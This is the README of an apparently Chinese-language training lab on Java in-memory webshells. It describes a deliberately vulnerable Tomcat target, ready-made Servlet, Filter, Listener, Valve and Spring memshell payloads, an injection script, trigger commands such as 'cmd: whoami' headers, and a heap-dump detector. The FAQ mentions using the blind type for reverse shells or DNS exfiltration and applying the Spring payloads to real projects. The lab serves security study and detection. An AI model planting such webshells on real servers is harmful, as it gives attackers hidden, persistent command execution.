# 🛠️ Java 内存马学习靶场

> 基于先知社区文章《[从零掌握java内存马大全](https://xz.aliyun.com/news/18301)》的**可复现实战靶场 + 原理精讲 + 检测防御**一体化交付。
> 原文作者：手术刀；理论基础：W01fh4cker 的 [LearnJavaMemshellFromZero](https://github.com/W01fh4cker/LearnJavaMemshellFromZero)。

---

## 一、这个仓库给你什么

| 目录 | 内容 |
|------|------|
| **`target-app/memshell-viz/`** | ⭐ **可视化靶场**：解剖式注入 + 请求链路追踪 + 结构化 dump，理解原理的核心入口 |
| `docs/01-原理与请求链路.md` | 内存马是什么、为什么、Tomcat 请求链路、分类全景 |
| `docs/02-内存马注入点图谱.md` | 每类内存马的"对象/字段/方法"对照表 + 代码 |
| `docs/03-检测与防御.md` | 检测手法 + 防御手段 + 应急 checklist |
| `docs/04-工具手法实战.md` | 注入/连接/检测完整工具链（冰蝎/哥斯拉/arthas/jattach）|
| `docs/05-可视化靶场使用指南.md` | 可视化靶场的核心理念与 30 分钟学习路径 |
| `payloads/` | 6 类可直接用的内存马 JSP（Servlet/Filter/Listener/Valve/Spring×2），配合 inject.py 做"实战验证" |
| `agent/` | Java Agent 型内存马骨架（MemAgent.java） |
| `tools/inject.py` | 一键注入 + 触发验证脚本（交互式菜单，不用记参数） |
| `tools/detect.py` | 内存马检测脚本（heap dump 扫描） |
| `tools/inject_agent.py` | Agent attach 注入说明 |
| `target-app/` | 靶场漏洞入口（模拟"已拿到代码执行"的落脚点） |
| `docker-compose.yml` | 一键起环境 |

> 💡 **两个靶场定位不同**：
> - `memshell-viz/`（**理解原理**）—— 把 StandardContext 内部结构实时 dump 出来，看内存马"往里塞了什么、塞到哪"
> - `payloads/` + `inject.py`（**实战验证**）—— 用工具注入、触发、检测，验证"无文件、重启失效"等特性

---

## 二、快速开始

### 前置条件
- Docker Desktop（本机已装，但需**先启动 Docker 引擎**）

### 启动靶场

```bash
cd java-memshell-lab
docker compose up -d --build
```

启动后访问：**http://localhost:8888/memshell/index.jsp**

> ⚠️ 若 `docker ps` 报 `npipe:////./pipe/dockerDesktopLinuxEngine` 连接失败，说明 Docker Desktop 引擎没启动，先打开 Docker Desktop 等它启动完成。

### 复现一条完整链路（以 Filter 型为例）

```bash
# 1. 访问靶场，确认"命令执行沙盒"可用（模拟落脚点）
curl "http://localhost:8888/memshell/index.jsp?cmd=id"

# 2. 注入 Filter 内存马
python3 tools/inject.py filter --url http://localhost:8888 --cmd whoami

# 3. 验证：删除 payload jsp 文件，内存马依然存活（证明"无文件"）
docker exec java-memshell-lab rm -f /usr/local/tomcat/webapps/memshell/payloads/filter.jsp
curl -H "cmd: whoami" "http://localhost:8888/memshell/index.jsp"
# ↑ 仍然回显命令结果 → 内存马活在你删掉的文件之外

# 4. 重启验证"重启失效"
docker restart java-memshell-lab
curl -H "cmd: whoami" "http://localhost:8888/memshell/index.jsp"
# ↑ 命令不再执行 → 内存马随重启消失

# 5. 检测
python3 tools/detect.py --container java-memshell-lab
```

---

## 三、各类内存马触发方式速查

| 类型 | 注入 payload | 触发方式 |
|------|-------------|---------|
| Servlet | `/payloads/servlet.jsp` | `GET /memshell-servlet?cmd=whoami` |
| Filter | `/payloads/filter.jsp` | 任意路径 + 头 `cmd: whoami` 或 `?cmd=` |
| Listener | `/payloads/listener.jsp` | 任意请求 `?cmd=`，结果在 `docker logs`（盲打）|
| Valve | `/payloads/valve.jsp` | 任意路径 + `?cmd=` 或头 `X-Cmd` |
| Spring Controller | `/payloads/spring-controller.jsp` | `GET /memshell-spring?cmd=`（需 Spring 项目）|
| Spring Interceptor | `/payloads/spring-interceptor.jsp` | 任意路径 + `?cmd=`（需 Spring 项目）|
| Agent | 见 `tools/inject_agent.py` | 依赖改的字节码 |
| WebSocket | `/payloads/websocket.jsp` | `ws://localhost:8888/memshell/memshell-ws` |

---

## 四、学习路径建议

1. **先读文档**：`docs/01` → `docs/02`，搞懂"为什么"和"注入到哪"
2. **动手注入**：从 Filter 型开始（最常用），逐步复现其他类型
3. **理解差异**：对比 Servlet 和 Filter 的注入代码，理解"注册路由 vs 插队请求链"
4. **检测对抗**：注入后用 `detect.py` 找它，理解"内存马能躲文件、躲不了内存"
5. **进阶**：研究 Agent 型（字节码改造），这是"最通用"的方向

---

## 五、特别说明

- 本靶场**仅用于授权环境下的安全学习与防御研究**。切勿用于未授权目标。
- 内存马是"拿权后维持权限"的技术，不是漏洞本身。学习它的目的是：**理解攻击手法，进而有效检测与防御**（见 `docs/03`）。
- Docker 引擎需先启动，否则 `docker compose up` 会连不上 daemon。

---

## 六、常见问题

**Q: Spring 类 payload 报"当前可能不是 Spring 项目"？**
A: 默认靶场是纯 Tomcat（非 Spring），Servlet/Filter/Listener/Valve 可正常复现。Spring 两类的 payload 代码可供你在真实 Spring 项目里使用，或另起 Spring Boot 靶场。

**Q: 为什么 Listener 型不回显？**
A: `ServletRequestListener` 只有 request 没有 response，是"盲打"。实战用它做反弹 shell 或 DNS 外带。

**Q: 如何扩展成 Spring Boot 靶场？**
A: 在 `docker-compose.yml` 里加一个 Spring Boot 服务即可，或参考 `spring-controller.jsp` 的注入逻辑自行搭建。
